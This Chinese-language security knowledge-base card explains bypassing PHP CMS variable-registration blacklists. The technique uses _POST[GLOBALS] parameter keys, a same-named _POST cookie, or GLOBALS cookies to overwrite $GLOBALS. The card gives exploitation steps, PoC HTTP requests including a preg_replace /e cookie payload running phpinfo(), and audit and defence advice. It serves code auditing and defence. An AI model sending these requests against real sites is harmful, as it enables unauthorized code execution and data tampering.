---
id: web-php-var-overwrite-superglobal-key-cookie-isset-globals-bypass
title: PHP 应用层变量变量注册的黑名单绕过：超全局名 _POST 作请求参数键 + 同名 Cookie 让 isset($_COOKIE) 检查短路，展开后覆盖 $GLOBALS
type: scenario
domain: web
path: web/php
technique: php-var-overwrite-superglobal-key-cookie-isset-globals-bypass
tags:
- php
- variable-overwrite
- globals
- superglobal
- cookie
- filter-bypass
- cms
- code-audit
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1275
  verified_at: '2026-12-14T22:17:45+08:00'
  notes: 已对照原文及 5 张图核对：filter 先注册后检查、早期黑名单 ^(cfg_|GLOBALS) 漏 _ 时 _POST[GLOBALS][test] 换名覆盖、9.93 黑名单含 _POST 时同名 Cookie 使 !isset($_COOKIE[$_k]) 短路、9.95 仅检查 $_REQUEST 而 request_order=GP 使 Cookie 键不在检查集合（对应图 01/02/05）均与原文一致；原文未声明受影响版本，未设 affected_versions；无来源字段，路径合法。未验证点：GLOBALS 覆盖升级为完整 RCE 原文仅作思路提及，未复现。
url: /docs/web/php/web-php-var-overwrite-superglobal-key-cookie-isset-globals-bypass/
draft: false
kb_aliases:
- 变量覆盖黑名单绕过
- _POST[GLOBALS] 覆盖
- 同名 Cookie 跳过检查
- isset($_COOKIE) 短路
- 应用层 register_globals 绕过
- 超全局名作参数键
---

## 一句话结论

老式 PHP CMS 用 `foreach($_REQUEST as $k=>$v)` 对键名做 `^(cfg_|GLOBALS|...)` 黑名单、再用 `foreach(_GET/_POST/_COOKIE as ...) ${$k} = $v` 把请求参数注册成全局变量时，可以拿超全局名本身当参数键绕过：早期黑名单不含 `_`，直接传 `?_POST[GLOBALS][x]=1` 让第一轮把 `$_POST` 覆盖成攻击者数组、第二轮再展开出 `GLOBALS` 键覆盖 `$GLOBALS`；黑名单补上 `_POST` 后，若检查条件带 `!isset($_COOKIE[$_k])`，同时发送同名 Cookie `_POST` 即可让该键跳过检查，覆盖照常发生。

## 原理

- **注册循环的变量变量语义**：`foreach (array('_GET','_POST','_COOKIE') as $r) { foreach ($$r as $k => $v) { ${$k} = _RunMagicQuotes($v); } }` 会把每个参数键当作变量名注册进当前符号表。键为 `GLOBALS` 时 `${'GLOBALS'}` 就是 `$GLOBALS` 超全局数组本身；键为 `_POST` 时 `${'_POST'}` 就是 `$_POST` 超全局——请求参数可以直接改写超全局。
- **第一层过滤只看键名**：过滤循环遍历 `$_REQUEST`，键名命中 `^(cfg_|GLOBALS)` 才拒绝。`_POST` 不以 `cfg_`/`GLOBALS` 开头，早期版本直接放行；随后注册循环先遍历 `_GET`，把攻击者传入的 `_POST` 数组整体赋给 `$_POST`，再遍历已被替换的 `_POST`，其键 `GLOBALS` 触发 `${'GLOBALS'}` 赋值——外层检查看到的是 `_POST`，内层展开出的却是 `GLOBALS`，黑名单被“换名”绕过。
- **第二层：`!isset($_COOKIE[$_k])` 的短路**：9.93 一类版本把 `_GET/_POST/_COOKIE/...` 加进黑名单，但条件写成 `if (m_eregi('^(cfg_|GLOBALS|_GET|_POST|_COOKIE|...)', $_k) && !isset($_COOKIE[$_k])) exit;`。只要请求里同时带一个名为 `_POST` 的 Cookie，`isset($_COOKIE['_POST'])` 为真，整个条件为假，键 `_POST` 不被拒绝；注册循环照旧把 `$_POST` 换成攻击者数组并展开 `GLOBALS`。Cookie 在这里只用于满足 isset 条件，值不重要。
- **第三层：集合不一致**：后续版本把检查改成只遍历 `$_REQUEST`，而注册循环仍遍历 `_COOKIE`。PHP 5.3 起 `request_order` 默认 `GP`，`$_REQUEST` 不含 Cookie，于是 Cookie 键 `GLOBALS` 不在检查范围、却会在注册循环生效（该机制在 Discuz 等老 CMS 上已被用于 RCE，见关联卡）。
- **影响**：`$GLOBALS` 被覆盖意味着全局配置（数据库主机/账号/口令、缓存数组、开关）可被请求参数改写。原文提到旧版 SeaCMS 中存在把数据库配置指向攻击者 MySQL、进而控制数据并 getshell 的历史利用；本文只在测试脚本中验证了 `$GLOBALS['test']` 被覆盖，未给出该 CMS 上完整的 RCE 复现，实际危害需结合目标代码确认。
- **边界**：只影响“先过滤后注册且黑名单不全”或“检查集合与注册集合不一致”的应用层实现，与 `register_globals` 指令无关；现代框架统一从 Request 对象取值、先白名单校验键名时链失效。

## 触发条件

- 应用层存在 `foreach ($_REQUEST as ...)` 黑名单过滤 + `foreach (_GET/_POST/_COOKIE ...) ${$k} = ...` 注册的代码组合（老式 CMS 常见）。
- 黑名单缺失 `_`（早期）、或检查条件含 `!isset($_COOKIE[$_k])`（可用同名 Cookie 短路）、或检查用 `$_REQUEST` 而注册遍历 `$_COOKIE`（request_order=GP）。
- 攻击者能控制请求参数键名（GET/POST/Cookie），且目标未在 Web 服务器/WAF 层拦截 `_POST[`、`GLOBALS[` 这类数组参数名。
- 目标代码中存在依赖 `$GLOBALS`/全局配置的安全敏感逻辑（数据库连接、缓存、权限开关）才能把覆盖升级为实际危害。

## 利用步骤

1. 审计公共初始化文件：定位 `$_REQUEST` 黑名单循环与 `${$k}` 注册循环，确认黑名单内容、检查条件与遍历的超全局集合。
2. 若黑名单不含 `_`：直接发送 `?_POST[GLOBALS][test]=1aaa`，让 `$_POST` 被替换为 `array('GLOBALS'=>array('test'=>'1aaa'))`，注册循环展开后覆盖 `$GLOBALS['test']`。
3. 若黑名单包含 `_POST` 但条件带 `!isset($_COOKIE[$_k])`：在请求中加 `Cookie: _POST=1`，再发送同样的 `?_POST[GLOBALS][test]=1aaa`；`isset` 命中使过滤短路，覆盖仍然生效。
4. 若检查只遍历 `$_REQUEST`（request_order=GP）：把 `GLOBALS[...]` 放进 Cookie（不在 `$_REQUEST` 中），注册循环遍历 `_COOKIE` 时覆盖 `$GLOBALS`。
5. 验证：在页面/日志中观察被覆盖的全局变量（原文用 `$GLOBALS['test']` 前后 `var_dump` 对比）。
6. 升级利用：按目标代码寻找 `$GLOBALS` 中的数据库配置、缓存数组或开关；如能改写数据库连接指向攻击者 MySQL，可在后续查询/写入环节控制数据（原文称旧版 SeaCMS 存在此类路径，未附完整 PoC）。
7. 修复验证：把黑名单改为对每个超全局分别校验、去掉 `isset($_COOKIE)` 短路、禁止注册 `_` 开头的键后，上述请求应被拒绝。

## PoC

```http
GET /test2.php?_POST%5BGLOBALS%5D%5Btest%5D=1aaa HTTP/1.1
Host: 127.0.0.1
Cookie: _POST=1
```

原文测试脚本输出：覆盖前 `test:` 为空，覆盖后 `test:laaa`；`COOKIE 是否存在 _POST 键: 1`，证明同名 Cookie 让 `!isset($_COOKIE[$_k])` 检查失效。

Cookie 集合不一致变体（request_order=GP）：

```http
GET /index.php HTTP/1.1
Host: target
Cookie: GLOBALS[_DCACHE][smilies][searcharray]=/.*/eui; GLOBALS[_DCACHE][smilies][replacearray]=phpinfo();
```

## 变体与关联

- **request_order=GP 的 Cookie GLOBALS 绕过**：[[web-php-rce-discuz-globals-cookie-overwrite-preg-replace-e]]（同一“检查集合不含 Cookie、注册循环含 Cookie”机制，最终落到 `preg_replace /e` RCE）。
- **其他超全局目标**：[[web-php-seacms-variable-override-session-admin-hashstr-getshell]]（黑名单漏 `_SESSION`，覆盖管理员会话 + 普通用户登录写 hashstr 进后台）、[[web-generic-auth-duomicms-variable-override-session-forge]]（`$$_request` 覆盖 `_SESSION` 伪造会话）。
- **变体方向**：键名换成 `_REQUEST`/`_SERVER`/`_FILES` 等未列入黑名单的超全局；条件里的 `isset($_COOKIE[$k])` 也可用同名 GET/POST 键在其他实现中出现；黑名单用前缀匹配时可用数组键嵌套绕过。
- **边界**：现代 PHP 应用多用 `filter_input`/框架 Request，先白名单后赋值；`register_globals` 已移除，本类问题只存在于应用层自建注册逻辑。

## 检测与防御

- **代码审计**：grep `foreach ($_REQUEST`、`${$k}`、`$$_request`、`extract(`、`parse_str(`；重点检查过滤与注册是否同一集合、黑名单是否覆盖 `_` 前缀与全部超全局名、条件中是否有 `isset($_COOKIE[...])` 之类可被请求满足的短路。
- **修复**：不要实现 register_globals 式批量注册；必须注册时先做键名白名单（拒绝 `_` 开头与所有超全局名），并对 `_GET/_POST/_COOKIE` 分别校验、校验后再赋值；`extract` 使用 `EXTR_SKIP`；丢弃 `GLOBALS` 键。
- **加固/检测**：WAF 对参数名中出现 `GLOBALS`、`_POST`、`_SESSION`、`_FILES` 的请求告警；日志中同一请求同时出现 `_POST[...]` 数组参数与 `_POST` Cookie 是典型绕过特征；升级到不再使用变量变量注册的版本。
